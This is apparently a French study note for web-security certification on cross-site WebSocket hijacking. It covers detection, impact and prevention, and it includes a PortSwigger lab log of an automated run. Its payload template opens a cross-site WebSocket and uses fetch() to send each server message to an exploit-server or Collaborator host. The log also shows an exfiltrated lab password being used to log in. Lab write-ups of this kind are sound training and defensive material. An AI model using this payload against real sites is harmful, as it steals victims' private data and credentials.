---
tags: [bscp, client-side, websockets, csrf]
niveau: practitioner
statut: fait
---
# WebSocket - Cross-site WebSocket hijacking (CSWSH)

## En bref
- Un CSRF appliqué au handshake WebSocket. La page de l'attaquant ouvre une WS cross-site vers l'application cible, le navigateur de la victime joint automatiquement le cookie de session.
- Contrairement au CSRF classique, l'interaction est **bidirectionnelle** : l'attaquant envoie des messages et lit les réponses du serveur, en direct, dans le contexte de la victime.
- Condition : le handshake ne contient aucune valeur imprévisible (jeton CSRF, header custom non triggerable cross-origin) et le cookie `SameSite` n'est pas `Strict`.

## Principe
- Le handshake part en `GET` HTTP classique avant upgrade. La Same-Origin Policy n'empêche pas une page attaquante d'initier ce `GET` cross-origin, exactement comme pour un `<img src=...>`.
- Les cookies du site cible partent avec la requête, sauf `SameSite=Strict` ou un `Lax` strict.
- Une fois la WS établie, les messages ne sont pas soumis à la SOP. Contrairement à XHR/fetch où la réponse serait bloquée à la lecture cross-origin, le script attaquant a un accès complet en lecture via `onmessage`.

## Détection
- Repérer le handshake dans Proxy > HTTP history (réponse `101 Switching Protocols`).
- Vérifier qu'il contient uniquement `Cookie: session=...` comme marqueur d'identité : pas de jeton CSRF dans la query, pas de header custom, pas de valeur imprévisible.
- Observer dans WebSockets history le trafic qui suit l'ouverture. Si le serveur rejoue des données sensibles (transcript, préférences, état privé) sur un message de contrôle type `READY`, c'est ce rejeu qu'on cible.

## Payload template
```html
<script>
    var ws = new WebSocket('wss://<LAB-ID>.web-security-academy.net/chat');
    ws.onopen = function() {
        ws.send("READY");
    };
    ws.onmessage = function(event) {
        fetch('https://<EXPLOIT-SERVER-ID>.exploit-server.net/exfil?msg=' + encodeURIComponent(event.data));
    };
</script>
```
- Remplacer les deux placeholders par les hosts de ta session.
- Variante sans exploit server : remplacer le `fetch(...)` par un `fetch('https://<COLLAB-ID>.oastify.com', {method:'POST', body:event.data})` pour un Burp Collaborator.
- Chaque message serveur devient une requête sortante indépendante, donc les messages multi-partie sont capturés séparément sans concaténation côté client.

## Impact
- Lecture de données sensibles (transcripts, états privés) renvoyées automatiquement au handshake ou à un message de contrôle.
- Exécution d'actions au nom de la victime : si l'application fait transiter des opérations sensibles par WS (passage de commande, changement de rôle), l'attaquant envoie les messages correspondants.
- Pivot post-exploitation : les credentials récupérés dans un chat (comme le lab) ouvrent les comptes correspondants.

## Pièges BSCP
- Le `fetch()` d'exfil doit partir en HTTPS si la page attaquante est servie en HTTPS : tout mix HTTP/HTTPS casse en mixed content côté Chrome.
- Le bot victime n'exécute la payload qu'après un délai variable (jusqu'à ~2 min dans les labs PortSwigger). Ne pas spammer DELIVER sous peine de voir la file de delivery se collapser.
- Un `fetch` vers un endpoint 404 sur l'exploit server est quand même loggé. L'exfil fonctionne même si la route n'existe pas côté serveur.
- `Sec-WebSocket-Key` ne compte pas comme protection : aléatoire, oui, mais non lié à la session.
- Le token devrait être dans la query du handshake (vérifié côté serveur) ou dans un header custom type `Sec-WebSocket-Protocol`, ou le cookie devrait être `SameSite=Strict`. Aucun des trois présent = CSWSH exploitable.

## Prévention
- Jeton CSRF dans la query du handshake, validé côté serveur et lié à la session.
- Cookies de session en `SameSite=Strict` (ou `Lax` si les flux legitimes ne traversent pas un POST cross-site, ce qui est le cas standard pour une WS).
- Vérification stricte du header `Origin` côté serveur (allowlist d'origines autorisées, refuser tout le reste).
- Combiner les trois : chacune a un contournement possible seule, aucune ne couvre tout.

## Journal des labs
### Lab: Cross-site WebSocket hijacking
This online shop has a live chat feature implemented using WebSockets.
To solve the lab, use the exploit server to host an HTML/JavaScript payload that uses a cross-site WebSocket hijacking attack to exfiltrate the victim's chat history, then use this gain access to their account.
#### Solution
**Reconnaissance du handshake**
1. Dans Burp browser, ouvrir le lab et cliquer "Live chat". Envoyer un message bidon.
2. Dans Proxy > WebSockets history, repérer la connexion `wss://<LAB-ID>.web-security-academy.net/chat`.
3. Dans Proxy > HTTP history, retrouver le GET `/chat` qui porte le handshake (réponse `101 Switching Protocols`). Vérifier que seul le cookie `session=` identifie l'utilisateur.
4. Observer que le client envoie `READY` et que le serveur rejoue en rafale le transcript. C'est ce rejeu qu'on va voler.

**Payload sur l'exploit server**

5. Coller la payload template dans Body, remplir les placeholders avec les hosts de la session, Store.
6. Cliquer View exploit depuis ton propre navigateur pour valider que la WS s'ouvre et que `fetch` ne plante pas. Transcript vide côté toi, c'est normal (pas la session de carlos).

**Livraison et récupération**

7. Cliquer Deliver exploit to victim. La victime (bot authentifié) charge la page, son navigateur ouvre la WS vers `/chat`, le cookie `session=` part avec le handshake cross-site. Le serveur rejoue tout le transcript, chaque message est pushé vers l'exploit server.
8. Ouvrir Access log, chercher les lignes `GET /exfil?msg=...`. URL-décoder (Burp Decoder, ou clic droit > Convert selection > URL > URL-decode).
9. Un des messages contient les identifiants de carlos (le support les cite explicitement dans le transcript).
10. Aller sur `/login`, s'authentifier avec `carlos` + le mot de passe trouvé. Le lab passe en Solved.

#### Run réel (automatisé via MCP Burp, 2026-12-07)
- Lab host : `0a1a003603a170f9808e035a00f10096.web-security-academy.net`
- Exploit server : `exploit-0a5f005a036370e48007026501060099.exploit-server.net`
- Chemin stocké : `/exploit`, exfil vers `/exfil?msg=...` sur le même host.
- POST d'enregistrement :
```
urlIsHttps=on&responseFile=%2Fexploit&responseHead=HTTP%2F1.1+200+OK%0A...&responseBody=<payload+URL-encoded>&formAction=STORE
```
puis même payload avec `formAction=DELIVER_TO_VICTIM`.
- Délai bot observé : ~2 min entre `DELIVER_TO_VICTIM` et l'arrivée des GET `/exfil?msg=...` (IP interne `10.0.3.112`).
- Transcript exfiltré, ligne clé :
```
{"user":"Hal Pline","content":"No problem carlos, it&apos;s ya83cgmzv88q5c2y1fvl"}
```
- Login `POST /login` avec `username=carlos&password=ya83cgmzv88q5c2y1fvl&csrf=<token>` → 302 vers `/my-account?id=carlos`, bannière passe à `is-solved`.

## Voir aussi
- [[WebSockets]] (overview)
- [[WebSockets-altering-handshake]]
- [[CSRF]]
- [[CSRF-bypass-samesite]]
